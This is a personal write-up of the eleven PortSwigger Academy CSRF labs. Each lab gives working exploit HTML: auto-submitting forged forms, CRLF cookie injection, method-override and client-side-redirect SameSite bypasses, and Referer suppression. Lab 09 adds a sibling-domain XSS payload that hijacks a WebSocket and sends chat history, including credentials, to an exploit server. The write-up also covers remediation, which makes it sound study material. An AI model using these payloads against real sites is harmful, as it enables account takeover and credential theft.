---
layout: default
title: "PortSwigger — Cross-Site Request Forgery (CSRF)"
permalink: /write-ups/portswigger/csrf/
---

# PortSwigger — Cross-Site Request Forgery (CSRF)

## Overview

This page documents my notes and write-ups from the **Cross-Site Request Forgery (CSRF)** module of PortSwigger Web Security Academy.

CSRF is a web vulnerability that lets an attacker induce a victim's browser to send a state-changing request to an application where the victim is authenticated. Because the browser automatically attaches the victim's session cookie to any request aimed at the target domain, the server cannot distinguish the forged request from a legitimate one. The critical point is that the attacker never reads anything: they do not see the cookie or the response, they only *trigger* the action. This is the opposite of data-exfiltration bugs, where reading the response is the goal.

Three conditions must hold for a classic CSRF to be possible:

- **A relevant action:** something worth forging, such as changing an email address, a password, or a permission.
- **Cookie-based session handling:** the server identifies the user solely through a cookie that the browser sends automatically.
- **No unpredictable request parameters:** the attacker can construct the entire request in advance.

Remove any one of the three and classic CSRF breaks. The module is organised around the three defenses that attack the third condition and the surrounding assumptions:

- **CSRF tokens:** an unpredictable value the attacker cannot guess or read cross-origin.
- **SameSite cookies:** a browser-native control that decides whether the cookie travels on cross-site requests at all.
- **Referer validation:** server-side checking of where the request claims to originate.

A useful way to frame the whole module is a single recurring failure pattern: **the defense exists, but the validation is conditional or partial, so there is a door where it does not run**, and the attacker simply chooses to walk through that door. A second theme is **chaining**: several labs are only solvable by combining CSRF with a second, apparently minor weakness (HTTP response header injection, or an XSS on a sibling domain).

---

## Labs Covered and Main Technique

| # | Lab | Difficulty | Main Technique |
| --- | --- | --- | --- |
| 01 | CSRF vulnerability with no defenses | Apprentice | Auto-submitting form (baseline) |
| 02 | Token validation depends on request method | Apprentice | POST to GET method change |
| 03 | Token validation depends on token being present | Apprentice | Omit the token parameter |
| 04 | Token not tied to user session | Practitioner | Reuse the attacker's own valid token |
| 05 | Token tied to a non-session cookie | Practitioner | Cookie injection via CRLF in a gadget |
| 06 | Token duplicated in cookie | Practitioner | Double-submit: inject cookie, mirror value |
| 07 | SameSite Lax bypass via method override | Practitioner | GET navigation + `_method=POST` |
| 08 | SameSite Strict bypass via client-side redirect | Practitioner | Path traversal in a client-side redirect |
| 09 | SameSite Strict bypass via sibling domain | Practitioner | Sibling-domain XSS chained to CSWSH |
| 10 | Referer validation depends on header being present | Practitioner | Suppress the Referer (`no-referrer`) |
| 11 | CSRF with broken Referer validation | Practitioner | Target domain in query + `unsafe-url` |

---

# Lab 01 — CSRF vulnerability with no defenses

## Objective

The email-change function is vulnerable to CSRF. Host an HTML page on the exploit server that, when visited, changes the victim's email address.

## Methodology

Logged in as `wiener:peter` and changed my own email while intercepting the request. The change was a plain:

```
POST /my-account/change-email
Content-Type: application/x-www-form-urlencoded

email=test@test.com
```

The request carried nothing beyond the session cookie to establish identity, no token, no unpredictable parameter, so all three CSRF conditions were present. I hosted an auto-submitting form on the exploit server:

```html
<form action="https://LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="pwned@evil.com">
</form>
<script>document.forms[0].submit();</script>
```

Delivering it to the victim changed their email, solving the lab.

## Finding

This is the base skeleton reused across the entire module: a hidden form aimed at the target endpoint, auto-submitted by script so no interaction is required. The POST leaves the victim's browser with their session cookie attached automatically.

## Impact

Full account takeover primitive: an attacker who can change the email can usually trigger a password reset to the new address. The lab validates an effect (the email changed), and the forged request is indistinguishable from a legitimate one at the server.

## Lesson Learned

A state-changing action authenticated only by an automatically-sent cookie is forgeable. The standard defense is an anti-CSRF token. Worth noting that this "no defenses" scenario is rare in practice today, not because delivery is unlikely, but because modern browsers apply `SameSite=Lax` by default, which already blocks most automatic cross-site POSTs, a direct lead into the SameSite block.

---

# Lab 02 — CSRF where token validation depends on request method

## Objective

Change the victim's email. The change-email request includes a CSRF token.

## Methodology

The request was a POST carrying `email` and `csrf` in the body. In Repeater I changed the method to GET and removed the token:

```
GET /my-account/change-email?email=pwned@evil.com
```

The server returned 302 and changed the email, confirming it does not validate the token on GET. Exploit:

```html
<form action="https://LAB-ID.web-security-academy.net/my-account/change-email" method="GET">
  <input type="hidden" name="email" value="pwned@evil.com">
</form>
<script>document.forms[0].submit();</script>
```

## Finding

The application only validates the token when the method is POST. On GET it never looks for the `csrf` field. Switching POST to GET does not *bypass* the check, it *skips* it entirely.

## Impact

A validation gap keyed to the HTTP method. The defense is present but has a door (GET) where it never runs.

## Lesson Learned

Token validation must be enforced on every method that performs the action, ideally the action should not be reachable by GET at all. A practical pitfall surfaced here: a GET form **discards any query string in the `action`** and rebuilds it from the form's own fields. My first attempt put `email` in the `action` URL with no input and got "missing parameter", the data must come from an `<input>`.

---

# Lab 03 — CSRF where token validation depends on token being present

## Objective

Change the victim's email. The request includes a CSRF token.

## Methodology

In Repeater I deleted the `csrf` parameter from the body (keeping POST) and the email changed anyway. Exploit is the base form with **no** token field:

```html
<form action="https://LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="pwned@evil.com">
</form>
<script>document.forms[0].submit();</script>
```

## Finding

The server validates the token only *if it is present*. A classic logic flaw of the form `if (request.has('csrf')) { validate() }`, where the validation is bound to the field's presence rather than required. With no field, the branch never executes.

## Impact

Same conditional-validation pattern as Lab 02, keyed this time to the presence of the parameter rather than the method.

## Lesson Learned

Token validation must be mandatory: a missing token must be a rejection, not a skip. "What the form does not send, the server does not require" captures the flaw across Labs 02 and 03.

---

# Lab 04 — CSRF where token is not tied to the user session

## Objective

Change the victim's email. The token is validated but not bound to the session. Accounts available: `wiener:peter` and `carlos:montoya`.

## Methodology

The lab name gives the attack away: if the token is not tied to the session, any *valid* token works, so I use my own. I took a valid `csrf` value from my own `wiener` session and embedded it in the exploit alongside the target email:

```html
<form action="https://LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="pwned@evil.com">
  <input type="hidden" name="csrf" value="VALID-TOKEN-FROM-ATTACKER-SESSION">
</form>
<script>document.forms[0].submit();</script>
```

Tested it against the `carlos` account and the email changed, confirming a token from one session is accepted in another.

## Finding

The defense only filters *invalid* tokens: it never checks *whose* token it is. The token is not bound to the session.

## Impact

Unlike Labs 01 to 03, this attack has an extra prerequisite: the attacker needs a valid token, therefore an account on the application, to mint one for themselves. This mirrors the XSS "Exploiting XSS to perform CSRF" lab from the opposite side: there the token *was* tied to the session, so the token had to be *stolen* from the victim via same-origin XSS. Here, because it is *not* tied, stealing is unnecessary, owning an account is enough.

## Lesson Learned

A CSRF token must be bound to the user's session so a token minted for one user is rejected for another. A note on a model error I corrected: the token regenerating on each page refresh does *not* mean the server expects the token from the previous page or enforces a navigation flow, the server simply accepts any token from its pool of valid values.

---

# Lab 05 — CSRF where token is tied to a non-session cookie

## Objective

Change the victim's email. The token is tied to a cookie, but that cookie is not the session cookie. Accounts: `wiener:peter` and `carlos:montoya`.

## Methodology

The change-email request carried `csrf` in the body and two cookies, `session` and `csrfKey`. Hypothesis, confirmed by testing: the body `csrf` is validated against `csrfKey`, not against the session, so a valid `csrf` + `csrfKey` pair is accepted even with another user's session.

This is a relative of the **double-submit cookie** pattern: the server keeps no state and delegates the proof to the pairing of body value and cookie value. Its structural weakness is that if the attacker can *plant the cookie* in the victim's browser, they control both halves of the pair.

The exploit server cannot set a cookie for the target domain, and same-origin policy blocks cross-origin `document.cookie`. The way in was a gadget: the search function reflects the search term into a `Set-Cookie` response header (`Set-Cookie: LastSearchTerm=<search>`). I abused this with **HTTP response header injection** (CRLF) to inject a second, complete `Set-Cookie` line setting `csrfKey` to a value I also place in the form body.

A key pitfall: injecting `; csrfKey=...` does **not** create a second cookie. Everything after `;` in a `Set-Cookie` header is an *attribute* (`Secure`, `HttpOnly`, `Path`, `SameSite`, ...), so `csrfKey=...` becomes an unknown attribute and is discarded. One `Set-Cookie` header equals one cookie. To create a second cookie I had to inject a full new header line with CRLF (`%0d%0a`).

I also had to use `<img>` rather than `fetch`: a cross-origin `fetch` does not send cookies without `credentials:'include'`, and setting a cookie via a cross-origin `fetch` response runs into CORS. An `<img>` is a simple resource request, not subject to CORS, and its `onerror` guarantees ordering (cookie set before the POST fires). Form submission itself is never subject to CORS, which is exactly why CSRF works.

Final exploit:

```html
<form action="https://LAB/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="pwned@evil.com">
  <input type="hidden" name="csrf" value="ATTACKER-CSRF">
</form>
<img src="https://LAB/?search=a%0d%0aSet-Cookie:%20csrfKey=ATTACKER-CSRFKEY%3b%20SameSite=None" onerror="document.forms[0].submit();">
```

The `SameSite=None` on the injected cookie was required so the planted cookie would travel on the cross-site POST, the first appearance of SameSite as an obstacle in the module. (Modern browsers normally require `Secure` alongside `SameSite=None`, it worked here because the context is HTTPS.)

## Finding

The attack is a chain of two vulnerabilities: the anti-CSRF design (token tied to a non-session cookie) is not itself broken, but a second, minor-looking bug (input reflected into a `Set-Cookie` header, i.e. cookie injection) lets the attacker plant a valid `csrf`/`csrfKey` pair for the wrong user. Because the session is not part of the pairing, any session is accepted as long as the pair matches.

## Impact

A low-apparent-impact bug (reflection into `Set-Cookie`) becomes critical when chained with the anti-CSRF design. In a report these would be documented as two separate findings plus the chaining that makes exploitation possible.

## Lesson Learned

Bind the token to the session, not to a secondary cookie, and treat response-header reflection as a real vulnerability. On the encoding side, two ideas transferred forward: CRLF must be percent-encoded (`%0d%0a`) because raw control characters cannot travel in a URL, they are decoded back to real bytes server-side at the point where the header is built: and `%0d%0a` (the real bytes) is not the same as `%5Cr%5Cn` (the literal text `\r\n`), a mistake that encodes the *name* of the byte instead of the byte.

---

# Lab 06 — CSRF where token is duplicated in cookie

## Objective

Change the victim's email. The application uses a pure double-submit cookie defense.

## Methodology

The server keeps no state, its only check is `body.csrf == cookie.csrf`. Unlike Lab 05, there is no valid token to obtain, the server has no registry, so I invent a value and use the same value on both sides. Using the same search-function cookie-injection gadget, I plant `csrf=fake` as a cookie and mirror `fake` in the form body:

Cookie-setting request (search gadget):

```
GET /?search=;%0d%0aSet-Cookie:%20csrf=fake%3b%20SameSite=None
```

Form (delivered together via `<img onerror>` as in Lab 05):

```html
<form action="https://LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="pwned@evil.com">
  <input type="hidden" name="csrf" value="fake">
</form>
```

## Finding

This closes the token block. The gradation across it: Lab 04 (token not tied to session, needs a valid token of mine) to Lab 05 (tied to a non-session cookie, needs a valid pair plus cookie planting) to Lab 06 (merely duplicated in a cookie, no valid token needed, invent and plant). The defense became "smarter" in name but this pure double-submit is the most fragile of the three.

## Impact

Trivial forgery with no account required: the attacker controls both the cookie (via injection) and the body value, and the server only checks that they match.

## Lesson Learned

Double-submit cookie is only as strong as the attacker's inability to set cookies on the domain. A session-bound, stateful token is the robust fix.

---

# Lab 07 — SameSite Lax bypass via method override

## Objective

Change the victim's email. The session cookie is treated as `SameSite=Lax` (the default when no attribute is set). There is no CSRF token.

## Methodology

The Lab 01 to 06 trick (auto-submitting cross-site POST) dies here: Lax blocks cross-site POSTs, so the session cookie does not travel and the request is unauthenticated. Lax *does* allow one thing cross-site: **top-level GET navigation**. But the action is POST-only (a raw GET returns "method not allowed"). The bridge is **method override**: the app accepts `_method=POST`, which makes the server route a GET as a POST. I confirmed in Repeater that `GET /my-account/change-email?email=...&_method=POST` performed the change.

Exploit uses a GET form (top-level GET navigation, Lax lets the cookie through) with `_method` as a field:

```html
<form action="https://LAB-ID.web-security-academy.net/my-account/change-email" method="GET">
  <input type="hidden" name="email" value="pwned@evil.com">
  <input type="hidden" name="_method" value="POST">
</form>
<script>document.forms[0].submit();</script>
```

## Finding

Two pieces working together: GET to pass the Lax restriction, `_method=POST` to satisfy the server's method requirement. `_method` must be a form field, not a query string in the `action` (a GET form discards the action's query and rebuilds it from the fields, the same pitfall as Lab 02).

## Impact

SameSite Lax relies on the convention that GET is a "safe" method with no side effects. Method override breaks that convention by letting a GET perform a POST, so a defense anchored to the method is undermined by a feature that decouples the method from the effect.

## Lesson Learned

Do not offer method-override on state-changing endpoints, and do not treat GET as inherently safe. Heuristic defenses fall when the application violates the assumption they rely on.

---

# Lab 08 — SameSite Strict bypass via client-side redirect

## Objective

Change the victim's email. The session cookie is `SameSite=Strict`.

## Methodology

Strict blocks the cookie on *every* cross-site request, including top-level GET navigation, so the Lab 07 gap does not exist. The only opening: a request that **originates inside the site itself** is same-site, so the cookie travels. The technique is to find a **client-side redirect** within the target and make the victim navigate to the page that contains it, the final redirect originates from inside the site.

The distinction that matters: a server-side 302 redirect keeps the original (cross-site) origin context, so the Strict cookie does *not* travel: a client-side redirect (`window.location = ...`) is initiated by code running *on the target's page*, so it is same-site and the cookie *does* travel.

The gadget was a JavaScript function that redirects after a comment confirmation, building the destination by string concatenation from a URL parameter:

```javascript
redirectOnConfirmation = (blogPath) => {
    setTimeout(() => {
        const url = new URL(window.location);
        const postId = url.searchParams.get("postId");
        window.location = blogPath + '/' + postId;
    }, 3000);
}
```

This was not a reflected input, it was JS *behaviour* (a `setTimeout` redirect), so it only surfaced by reading the client (view-source, DevTools Sources, the `.js` files), not by testing payloads in fields. The solution is **path traversal** in `postId`: it need not be a number. `../` makes the browser normalise the path and climb a directory. `/post/` + `../my-account/change-email?...` normalises to `/my-account/change-email?...`. Same primitive as filesystem path traversal, applied to a URL built by JS in the browser.

Exploit:

```html
<form action="https://LAB-ID.web-security-academy.net/post/comment/confirmation" method="GET">
  <input type="hidden" name="postId" value="../my-account/change-email?submit=1&email=pwned@evil.com">
</form>
<script>document.forms[0].submit();</script>
```

Here the change-email was reachable by GET (`submit=1` flag), so no method override was needed (the difference from Lab 07).

## Finding

Strict blocks cross-site but not same-site. A client-side redirect converts a cross-site attack into a same-site move inside the target. A parameter-order detail bit me when testing in a raw URL: an unencoded `&` is a parameter separator for the page's `searchParams`, so it cut `postId` short. In the form it is a non-issue because a GET form percent-encodes field values (`&`→`%26`, `?`→`%3F`), keeping the whole string inside `postId`.

## Impact

An open or semi-open client-side redirect becomes a SameSite Strict bypass when it can be pointed at a state-changing endpoint.

## Lesson Learned

Client-side redirects that build a destination from user-controlled input are dangerous even without classic open-redirect impact. When a page "moves on its own", read the JS, recon is not only "where does my input appear" but "what code runs here and what does it consume from the URL".

---

# Lab 09 — SameSite Strict bypass via sibling domain

## Objective

The live-chat feature is vulnerable to cross-site WebSocket hijacking (CSWSH). Log in to the victim's account. The session cookie is `SameSite=Strict`.

## Methodology

This chains two primitives (an XSS on a sibling domain + CSWSH) to defeat `SameSite=Strict`. CSWSH is covered in depth in my [WebSockets write-up](/write-ups/portswigger/websockets/). The new element here is the sibling-domain layer.

Because the cookie is Strict, a CSWSH launched directly from the exploit server (fully cross-site) would not carry the cookie, so the handshake would be unauthenticated. The fix is to run the CSWSH from a context that is **same-site** with the target so the Strict cookie travels. Recall `site` = scheme + eTLD+1 (the subdomain does not count), so a **sibling domain** (same eTLD+1, different subdomain) is same-site. If I can execute JS on that sibling via an XSS, the WebSocket handshake it opens to the target is same-site and the cookie rides along.

Finding the sibling was the recon lesson: it was not in the HTML/DOM/JS. It surfaced in a **response header**, the response to `/resources/js/chat.js` carried `Access-Control-Allow-Origin: https://cms-LAB-ID.web-security-academy.net`, a CORS header that declared the relationship between the two domains. The sibling was a login page whose `username` field reflects into a `<p>` on an invalid user, giving a reflected XSS.

The exploit is a top-level redirect from the exploit server to the sibling's `/login`, with the full CSWSH script embedded (encoded) in the `username` parameter. Logically the injected script is:

```javascript
var ws = new WebSocket('wss://LAB-ID.web-security-academy.net/chat');
ws.onopen = function(){ ws.send('READY'); };
ws.onmessage = function(event){
    fetch('https://EXPLOIT-SERVER.exploit-server.net/exfil?d=' + encodeURIComponent(event.data));
};
```
```
https://cms-LAB-ID.web-security-academy.net/login?username=%3Cscript%3Evar+ws=new+WebSocket('https://LAB-ID.web-security-academy.net/chat');+ws.onopen=function(){ws.send('READY');};+ws.onmessage=function(event){fetch('https://EXPLOIT-SERVER.exploit-server.net/exfil?d='%2BencodeURIComponent(event.data));};%3C/script%3E&password=a
```

The hard part was **three nested layers of encoding**, each defeating one decode step:

1. **Exploit-server HTML:** the payload's closing `</script>` would close the exploit page's own `<script>`, so the angle brackets are encoded as `%3C`/`%3E`.
2. **Query string:** the `+` concatenation operator decodes to a space, so it must be `%2B` (the form-urlencoded duality: `+` = space, `%2B` = literal `+`). The JS spaces are represented as `+`.
3. **Reflected HTML on the sibling:** the CMS decodes `%3C`/`%3E` back to `<script>` and executes it.

I first tried opening the WebSocket directly from the exploit server. The upgrade was refused (Strict does not send the cookie cross-site), which made the point concrete: if it worked from the exploit server, the XSS would not be needed. The CSWSH *must* run on the same-site sibling. Reading the exfiltrated chat history gave carlos's credentials, which I used to log in.

(Note: I wrote `https://` in the `WebSocket` constructor and it worked because the modern constructor normalises `http`→`ws` / `https`→`wss`, the canonical scheme is `wss://`.)

## Finding

The defense was present and correctly configured (`SameSite=Strict`). It was bypassed by an XSS on a *sibling* asset: everything runs in the victim's browser on a subdomain sharing the same eTLD+1, which is same-site, not cross-site, so SameSite simply does not apply.

## Impact

Full account takeover, achieved without touching the main application's own defenses. The security of a domain is only as strong as the weakest sibling that shares its site.

## Lesson Learned

SameSite protects against cross-*site*, and a sibling subdomain is not cross-site. Response headers (CORS, CSP, `Set-Cookie`) leak relationships and infrastructure the HTML does not show, read them during recon.

---

# Lab 10 — CSRF where Referer validation depends on the header being present

## Objective

Change the victim's email. There is no CSRF token, the application validates the `Referer` header.

## Methodology

The legitimate request carries `Referer: https://LAB-ID.web-security-academy.net/my-account?id=wiener`. In Repeater, sending the change with the `Referer` header **removed** was accepted, the validation only runs when the header is present. The attack is to suppress the Referer. Exploit:

```html
<meta name="referrer" content="no-referrer">
<form action="https://LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="pwned@evil.com">
</form>
<script>document.forms[0].submit();</script>
```

The `<meta name="referrer" content="no-referrer">` sets the document's Referrer Policy so the submission sends no Referer, and the presence-conditional validation is skipped.

## Finding

Same conditional-validation pattern as the token labs, keyed to the presence of the Referer. The correct value is `no-referrer` (the Referrer Policy spec value), not the legacy `never`, which modern Chrome ignores as invalid. The meta tag applies to the whole document, so it does not need to live inside the form, but it must appear before the request it affects (the `<head>` is the canonical place).

## Impact

This is a **fail-open** design: faced with the absence of the security signal (the Referer), the application fails *insecurely* by accepting. The secure behaviour is fail-closed, reject when the Referer is absent. A check that only protects when the signal is present is trivially bypassable because the attacker controls whether the signal appears, suppressing the Referer is one line of HTML.

## Lesson Learned

Referer validation must reject a missing Referer, not skip the check. This is the same conditional-validation flaw as Labs 02, 03, and 10: the defense exists but has a door where it does not run.

---

# Lab 11 — CSRF with broken Referer validation

## Objective

Change the victim's email. The application validates that the `Referer` header contains its own domain.

## Methodology

The validation is a loose "contains" check: the request is accepted if the Referer *contains* the lab domain anywhere. (The two loose-Referer vectors: "starts with", bypassed by putting the target domain as a subdomain of the attacker, `vulnerable.com.attacker.com`, and "contains", bypassed by putting the target domain in the attacker's query, `attacker.com/?vulnerable.com`. This lab is the "contains" case.)

A trap I fell into: the legitimate request carries the Referer *with* its query string (`?id=wiener`), which looked like "the browser does not truncate the query". But that request is **same-origin** (`Sec-Fetch-Site: same-origin`). The default policy `strict-origin-when-cross-origin` sends the full URL on same-origin requests but only the origin (no path, no query) on **cross-site** ones. My attack is cross-site, so the victim's Referer query *would* be truncated, functioning in Burp (where I edit the header by hand) but failing when delivered.

The fix has two parts:

1. `Referrer-Policy: unsafe-url` as a **response header** on the exploit server, forcing the full URL into the cross-site Referer instead of just the origin.
2. `history.pushState("", "", "/?LAB-ID.web-security-academy.net")` before submitting, to plant the lab domain in the query of the exploit *page* URL (which is what becomes the Referer, not the form's `action`).

Exploit page body:

```html
<form action="https://LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="pwned@evil.com">
</form>
<script>
  history.pushState("", "", "/?LAB-ID.web-security-academy.net");
  document.forms[0].submit();
</script>
```

Exploit-server response header:

```
Referrer-Policy: unsafe-url
```

## Finding

A `view exploit`-versus-`deliver` pitfall: putting the lab domain in the exploit's File path (`/exploit?LAB`) works in "view exploit" (I access the URL with the query in the bar) but fails on "deliver to victim" (the exploit server treats `?` as a separator and serves the file at the base path, so the bot arrives without the query). `pushState` solves it by rewriting the URL on the client, independent of how the victim arrives. Note the two spellings: the policy header is `Referrer-Policy` (two R's, correct), the origin header is `Referer` (one R, a 1996 HTTP typo), getting the spelling wrong breaks it.

On `history.pushState(state, title, url)`: the first two arguments (`""`, `""`) are positional placeholders, `state` is unused here and `title` is a legacy argument browsers ignore, only `url` matters. It rewrites the URL and history entry without reloading or issuing a request.

## Impact

Loose, substring-based Referer validation is bypassable by placing the target domain in the attacker's own URL. Same fail-open / weak-validation family as Lab 10, now by partial comparison rather than presence.

## Lesson Learned

Referer validation must parse the URL and verify the origin exactly, not run a substring match. And the Referer is an unreliable control overall: it is suppressible, truncated by privacy policies, and forgeable in its structure.

---

# General Takeaways

## Common Patterns Across Labs

Two ideas run through the module.

The first is **conditional or partial validation**. The token block, the Referer block, and parts of the SameSite block all share one shape: a defense that is present but does not run on some path the attacker can choose, a different method (Lab 02), a missing parameter (Lab 03), a missing header (Lab 10), a loose substring match (Lab 11), or a token that is checked for validity but not ownership (Labs 04 to 06). The attacker's job is to find the door where the check is absent and walk through it. The secure counterpart is always "fail closed": a missing or unexpected signal must be a rejection.

The second is **chaining**. The hardest labs are not solved by attacking the CSRF defense head-on but by combining CSRF with a second weakness: HTTP response-header injection to plant a cookie (Labs 05, 06), or a sibling-domain XSS to obtain a same-site execution context (Lab 09). A low-severity bug in isolation becomes critical as a link in a chain.

A third, quieter theme is **the browser's own model**: SameSite operates at the level of *site* (eTLD+1), not origin. Lax trusts GET as "safe", Referrer policies truncate cross-site. Every SameSite and Referer bypass is an exploitation of exactly one of these built-in rules.

## Testing Methodology

My general workflow for CSRF testing:

1. Identify state-changing actions and capture the request (method, parameters, cookies, and whether a token or Referer check is involved).
2. Probe the token: remove it, change the method, reuse a token from another session, to classify how (or whether) it is validated.
3. Check the cookie's `SameSite` attribute in the `Set-Cookie` response (or DevTools, Application, Cookies). Strict, Lax, or None determines which delivery vectors are viable.
4. Under Lax, look for a GET route to the action (method override, or an action already reachable by GET).
5. Under Strict, look for a same-site execution context: a client-side redirect, or an XSS on a sibling domain.
6. For Referer defenses, test removing the header and test placing the target domain in the attacker URL (as subdomain or as query), and remember cross-site truncation.
7. Look for cookie-setting gadgets (input reflected into `Set-Cookie`) when a defense depends on a cookie the attacker must control.
8. Always test the final PoC with "deliver to victim", not just "view exploit", same-origin behaviour can mask a cross-site failure.

## Remediation Notes

- Use a per-session, unpredictable CSRF token, validated on every method and required (reject when absent). Bind it to the session, not to a secondary cookie.
- Prefer `SameSite=Strict` or `Lax` for session cookies, and do not treat SameSite as a complete defense on its own, it is defeated by same-site execution contexts (sibling XSS, client-side redirects).
- Do not offer HTTP method override on state-changing endpoints.
- Validate the Referer (or better, the `Origin` header) by parsing and comparing the origin exactly: reject a missing header rather than skipping the check.
- Treat reflection into response headers (`Set-Cookie`) and client-side redirects built from user input as real vulnerabilities, they are CSRF chain links.
- Remember that the security of a site extends to all its subdomains: an XSS on a sibling is an XSS on the whole site for SameSite purposes.

---

# Final Reflection

The module is a tour of the three CSRF defenses and, more usefully, of how each one fails. The token labs teach conditional validation, the SameSite labs teach the browser's site/origin model and the gap between "safe method" convention and real effect. The Referer labs teach fail-open validation and the unreliability of the header itself.

The most transferable insight is that a correctly *present* defense is not a correctly *enforced* one. Over and over, the vulnerability was not the absence of a control but a door where the control did not run, and the attack was simply choosing that door. The second insight is chaining: the two hardest labs (the cookie-injection chain in Lab 05 and the sibling-XSS-plus-CSWSH chain in Lab 09) were solved not by defeating the anti-CSRF logic directly but by using a separate, lesser bug to satisfy its precondition. In a real engagement, that is where impact comes from, not from a single flaw, but from the composition of several.
